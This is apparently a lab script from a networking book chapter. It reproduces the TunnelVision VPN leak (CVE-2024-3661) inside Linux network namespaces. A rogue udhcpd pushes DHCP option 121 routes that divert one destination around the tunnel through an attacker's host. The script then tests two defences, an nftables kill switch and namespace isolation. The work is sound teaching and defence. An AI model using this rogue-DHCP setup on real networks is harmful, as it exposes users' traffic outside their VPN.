#!/bin/sh
# Chapter 16's runs inside the lab VM: TunnelVision (CVE-2024-3661), a
# Wi-Fi's welcome note (DHCP) that adds a route around the tunnel, and two
# ways to stop it. Five machines (network namespaces) and two streets:
#   the station Wi-Fi 192.0.2.0/24: Ira's laptop (192.0.2.1, from DHCP)
#     and Manav's (192.0.2.3); Ekta's router is 192.0.2.254;
#   the press's street 198.51.100.0/24: Raghav's box (198.51.100.2);
#   c16-net is Ekta's router and the internet, and plays a website at
#     198.51.100.80 that prints who sent it what (UDP port 8081).
# Inside the tunnel: Ira 10.9.0.1, Raghav 10.9.0.2, with chapter 9's
# config files (all traffic, FwMark 51820) and chapter 9's three rules.
# The DHCP server is busybox's udhcpd; Ira's DHCP client is dhcpcd. From
# code/, as root:
#   sudo sh ch16-what-goes-wrong/netns.sh leak ekta   # Ekta's router hands out the address
#   sudo sh ch16-what-goes-wrong/netns.sh leak rogue    # Manav's server, with option 121
#   sudo sh ch16-what-goes-wrong/netns.sh leak-wg-quick # the same, the kernel's WireGuard and wg-quick
#   sudo sh ch16-what-goes-wrong/netns.sh killswitch    # rogue, with a firewall on Ira's laptop
#   sudo sh ch16-what-goes-wrong/netns.sh netns         # rogue, the Wi-Fi card in its own namespace
#   sudo sh ch16-what-goes-wrong/netns.sh down
# The private keys in chapter 9's files are TEST KEYS from the book's
# fixed seed: never use them for anything real.
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
C9=$HERE/../ch09-roaming
POUCH=${POUCH:-$HERE/../target/release/pouch}
LOGS=${LOGS:-/tmp/pouch-ch16}
# Names nobody else picks: namespaces c16-*, bridges br16s and br16h,
# cables v16-*, the files under $LOGS.
P=c16-
NS="net ira wifi manav raghav"
[ "$(id -u)" = 0 ] || { echo "netns.sh: run it with sudo (namespaces, TUN devices and DHCP need root)" >&2; exit 1; }
if [ -z "${REAL:-}" ]; then
  export POUCH_SEED=${POUCH_SEED:-20261213} POUCH_NOW=${POUCH_NOW:-1797120000}
fi

down() {
  for n in $NS; do
    pids=$(ip netns pids "$P$n" 2>/dev/null || true)
    [ -n "$pids" ] && kill $pids 2>/dev/null || true
  done
  sleep 0.3
  for c in s-net h-net s-ira s-manav h-raghav; do ip link del "v16-$c" 2>/dev/null || true; done
  for n in $NS; do ip netns del "$P$n" 2>/dev/null || true; done
  rm -f /etc/wireguard/c16ira.conf /var/lib/dhcpcd/s-ira.lease
  for b in br16s br16h; do ip link del "$b" 2>/dev/null || true; done
}
cable() { # cable NS BRIDGE CARD [ADDRESS]
  ip link add "v16-$3" type veth peer name "$3" netns "$P$1"
  ip link set "v16-$3" master "$2" up
  [ -n "${4:-}" ] && ip -n "$P$1" addr add "$4" dev "$3"
  ip -n "$P$1" link set "$3" up
}
machines() { # machines [wifi]: with "wifi", Ira's Wi-Fi card goes in c16-wifi
  [ -x "$POUCH" ] || { echo "netns.sh: build pouch first: cd code && cargo build --release" >&2; exit 1; }
  down
  mkdir -p "$LOGS"
  cp "$POUCH" "$LOGS/pouch"; POUCH=$LOGS/pouch
  for b in br16s br16h; do ip link add "$b" type bridge; ip link set "$b" up; done
  for n in $NS; do
    ip netns add "$P$n"
    ip -n "$P$n" link set lo up
    ip netns exec "$P$n" sysctl -q -w net.ipv6.conf.all.disable_ipv6=1
  done
  cable net br16s s-net 192.0.2.254/24
  cable net br16h h-net 198.51.100.254/24
  ip -n ${P}net addr add 198.51.100.80/32 dev lo
  ip netns exec ${P}net sysctl -q -w net.ipv4.ip_forward=1
  ip -n ${P}net route add 10.9.0.0/24 via 198.51.100.2
  WIFI=ira; [ "${1:-}" = wifi ] && WIFI=wifi
  cable $WIFI br16s s-ira
  cable manav br16s s-manav 192.0.2.3/24
  ip -n ${P}manav route add default via 192.0.2.254
  # Manav passes on what he is given, quietly (no "use the router
  # directly" notes back to Ira's laptop)
  ip netns exec ${P}manav sysctl -q -w net.ipv4.ip_forward=1 \
    net.ipv4.conf.all.send_redirects=0 net.ipv4.conf.s-manav.send_redirects=0
  cable raghav br16h h-raghav 198.51.100.2/24
  ip -n ${P}raghav route add default via 198.51.100.254
  ip netns exec ${P}raghav sysctl -q -w net.ipv4.ip_forward=1
  # the website: one line per card it gets, with who sent it
  ip netns exec ${P}net python3 -u -c '
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind(("198.51.100.80", 8081))
while True:
    data, frm = s.recvfrom(2048)
    print("the website got from %s: %s" % (frm[0], data.decode()))
' >"$LOGS/site.txt" 2>&1 &
}
# dhcp_server NS CARD ROUTES: busybox udhcpd hands 192.0.2.1 to Ira's
# laptop; ROUTES are option 121's lines ("" for none)
dhcp_server() {
  _who=$1 _card=$2 _routes=$3
  {
    echo "start 192.0.2.1"; echo "end 192.0.2.1"; echo "max_leases 1"
    echo "interface $_card"; echo "lease_file $LOGS/leases-$_who"
    echo "pidfile $LOGS/udhcpd-$_who.pid"
    echo "opt subnet 255.255.255.0"; echo "opt router 192.0.2.254"; echo "opt lease 600"
    [ -n "$_routes" ] && echo "opt staticroutes $_routes"
  } >"$LOGS/udhcpd-$_who.conf"
  : >"$LOGS/leases-$_who"
  echo "$_who# udhcpd with:$(grep '^opt' "$LOGS/udhcpd-$_who.conf" | sed 's/^opt/;/' | tr -d '\n' | sed 's/^;/ /')"
  ip netns exec "$P$_who" busybox udhcpd -f "$LOGS/udhcpd-$_who.conf" >"$LOGS/udhcpd-$_who.log" 2>&1 &
  sleep 0.5
}
# dhcp_client NS: dhcpcd asks for an address, the router and option 121;
# it changes nothing but the card and the routes (-c /bin/true: no hook
# scripts, so the VM's own name server file is left alone)
dhcp_client() {
  printf 'option subnet_mask, routers, classless_static_routes\n' >"$LOGS/dhcpcd.conf"
  echo "$1# dhcpcd -4 -1 s-ira   (asks for an address, the router and option 121)"
  ip netns exec "$P$1" timeout 30 dhcpcd -f "$LOGS/dhcpcd.conf" -c /bin/true -4 -L -A -1 -B s-ira 2>&1 |
    grep -E 'offered|leased|route' | sed 's/^/  /'
}
ekta_capture() { # tcpdump on Ekta's router, the station side
  ip netns exec ${P}net tcpdump -i s-net -n -tt -U -w "$LOGS/ekta.pcap" 2>/dev/null &
  EKTA=$!
  ip netns exec ${P}manav tcpdump -i s-manav -n -tt -U -w "$LOGS/manav.pcap" host 198.51.100.80 2>/dev/null &
  MANAV=$!
  sleep 0.5
}
pouch_up() { # pouch_up NS CONF NAME: pouch from chapter 9's file
  echo "$1# pouch up --config ch09-roaming/$2 --name pouch0"
  ip netns exec "$P$1" "$POUCH" up --config "$C9/$2" --name pouch0 --for "$FOR" >"$LOGS/$3.txt" 2>&1 &
  for _ in $(seq 1 30); do ip -n "$P$1" link show pouch0 >/dev/null 2>&1 && break; sleep 0.1; done
}
card() { # card NS ADDRESS: the tunnel's card, as chapter 9's file says
  ip -n "$P$1" addr add "$2" dev pouch0
  ip -n "$P$1" link set pouch0 mtu 1420 up
}
rules() { # chapter 9's three rules for all traffic
  echo "ira# ip rule add not fwmark 51820 table 51820; ip route add default dev pouch0 table 51820"
  echo "ira# ip rule add table main suppress_prefixlength 0"
  ip -n ${P}ira rule add not fwmark 51820 table 51820
  ip -n ${P}ira route add default dev pouch0 table 51820
  ip -n ${P}ira rule add table main suppress_prefixlength 0
}
try() { # try NS: what Ira's programs do: two pings and the proof
  sleep 1
  echo "$1# ip route get 198.51.100.80"
  ip -n "$P$1" route get 198.51.100.80 | head -1 | sed 's/ *$//; s/uid [0-9]*//; s/ *$//'
  echo "$1# ping -c 3 10.9.0.2; ping -c 3 198.51.100.80"
  ip netns exec "$P$1" ping -c 3 -i 0.3 -W 1 10.9.0.2 | grep transmitted || true
  ip netns exec "$P$1" ping -c 3 -i 0.3 -W 1 198.51.100.80 | grep transmitted || true
  echo "$1# send \"Revati's card, proof v8: the map to the lawn\" to 198.51.100.80:8081"
  ip netns exec "$P$1" python3 -c '
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
try:
    s.sendto("Revati'"'"'s card, proof v8: the map to the lawn".encode(), ("198.51.100.80", 8081))
except OSError as e:
    print("  not sent: " + e.strerror)'
  sleep 1
}
report() { # what each watcher saw
  kill "$EKTA" "$MANAV" 2>/dev/null || true
  wait "$EKTA" "$MANAV" 2>/dev/null || true
  tcpdump -n -tt -r "$LOGS/ekta.pcap" 2>/dev/null >"$LOGS/ekta.txt"
  echo "--- Ekta's log (the station side of her router): $(wc -l <"$LOGS/ekta.txt") lines"
  echo "letters to 198.51.100.2.51820: $(grep -c '> 198.51.100.2.51820' "$LOGS/ekta.txt" || true); lines naming 198.51.100.80: $(grep -c '198.51.100.80' "$LOGS/ekta.txt" || true)"
  grep '198.51.100.80' "$LOGS/ekta.txt" | head -n 3 || true
  tcpdump -n -A -r "$LOGS/ekta.pcap" udp port 8081 2>/dev/null | grep -o "Revati's card[^.]*" | sed 's/^/  in the clear: /' || true
  echo "--- Manav's capture: $(tcpdump -n -r "$LOGS/manav.pcap" 2>/dev/null | wc -l) lines naming 198.51.100.80"
  tcpdump -n -tt -r "$LOGS/manav.pcap" 2>/dev/null | head -n 2
  echo "--- the website"
  if [ -s "$LOGS/site.txt" ]; then cat "$LOGS/site.txt"; else echo "(nothing arrived)"; fi
}
offer() { # option 121 in the offer, as tcpdump reads it, and its bytes
  echo "--- the offer, as Ekta's tcpdump reads it"
  tcpdump -n -vv -r "$LOGS/ekta.pcap" udp port 67 2>/dev/null |
    grep -E 'Classless-Static-Route \(121\), length' | head -n 1 | sed 's/^[[:space:]]*//'
  python3 "$HERE/option121.py" "$LOGS/ekta.pcap"
}
ROGUE="198.51.100.80/32 192.0.2.3 0.0.0.0/0 192.0.2.254"

case ${1:-} in
  leak)
    FOR=20
    machines
    pouch_up raghav raghav.conf raghav; card raghav 10.9.0.2/24
    ekta_capture
    if [ "${2:-}" = rogue ]; then dhcp_server manav s-manav "$ROGUE"
    else dhcp_server net s-net ""; fi
    dhcp_client ira
    echo "ira# ip route   (the main table, as DHCP left it)"
    ip -n ${P}ira route | sed 's/ *$//'
    pouch_up ira ira-full.conf ira; card ira 10.9.0.1/24
    rules
    try ira
    [ "${2:-}" = rogue ] && offer
    report
    ;;
  leak-wg-quick)
    FOR=20
    machines
    pouch_up raghav raghav.conf raghav; card raghav 10.9.0.2/24
    ekta_capture
    dhcp_server manav s-manav "$ROGUE"
    dhcp_client ira
    grep -v '^DNS' "$C9/ira-full.conf" >"$LOGS/c16ira.conf"
    install -m 600 "$LOGS/c16ira.conf" /etc/wireguard/c16ira.conf
    echo "ira# wg-quick up c16ira   (chapter 9's ira-full.conf without its DNS line)"
    ip netns exec ${P}ira wg-quick up c16ira 2>&1 | grep -E 'rule|route' | sed 's/^/  /'
    try ira
    echo "ira# wg show c16ira latest-handshakes"
    ip netns exec ${P}ira wg show c16ira latest-handshakes | sed 's/\t[0-9]*$/\t(a time)/'
    ip netns exec ${P}ira wg-quick down c16ira >/dev/null 2>&1 || true
    report
    ;;
  killswitch)
    FOR=20
    machines
    pouch_up raghav raghav.conf raghav; card raghav 10.9.0.2/24
    ekta_capture
    dhcp_server manav s-manav "$ROGUE"
    dhcp_client ira
    pouch_up ira ira-full.conf ira; card ira 10.9.0.1/24
    rules
    echo "ira# nft: out by pouch0, pouch's own marked letters and DHCP only; drop and count the rest"
    ip netns exec ${P}ira nft -f - <<'NFT'
table inet c16ks {
  chain out {
    type filter hook output priority 0; policy accept;
    oifname "lo" accept
    oifname "pouch0" accept
    meta mark 51820 accept
    udp dport 67 accept
    counter drop
  }
}
NFT
    try ira
    echo "ira# nft list chain inet c16ks out   (the drop rule's count)"
    ip netns exec ${P}ira nft list chain inet c16ks out | grep 'counter' | sed 's/^[[:space:]]*/  /'
    report
    ;;
  netns)
    FOR=20
    machines wifi
    pouch_up raghav raghav.conf raghav; card raghav 10.9.0.2/24
    ekta_capture
    dhcp_server manav s-manav "$ROGUE"
    dhcp_client wifi
    echo "wifi# ip route   (the Wi-Fi namespace: Manav's route is here)"
    ip -n ${P}wifi route | sed 's/ *$//'
    pouch_up wifi ira-full.conf ira
    echo "wifi# ip link set pouch0 netns c16-ira   (pouch's socket stays in the Wi-Fi namespace)"
    ip -n ${P}wifi link set pouch0 netns ${P}ira
    card ira 10.9.0.1/24
    ip -n ${P}ira route add default dev pouch0
    echo "ira# ip route   (Ira's programs: the tunnel's card is the only way out)"
    ip -n ${P}ira route | sed 's/ *$//'
    try ira
    report
    ;;
  down) down ;;
  *) echo "usage: sudo sh ch16-what-goes-wrong/netns.sh leak ekta|leak rogue|leak-wg-quick|killswitch|netns|down" >&2; exit 1 ;;
esac
down
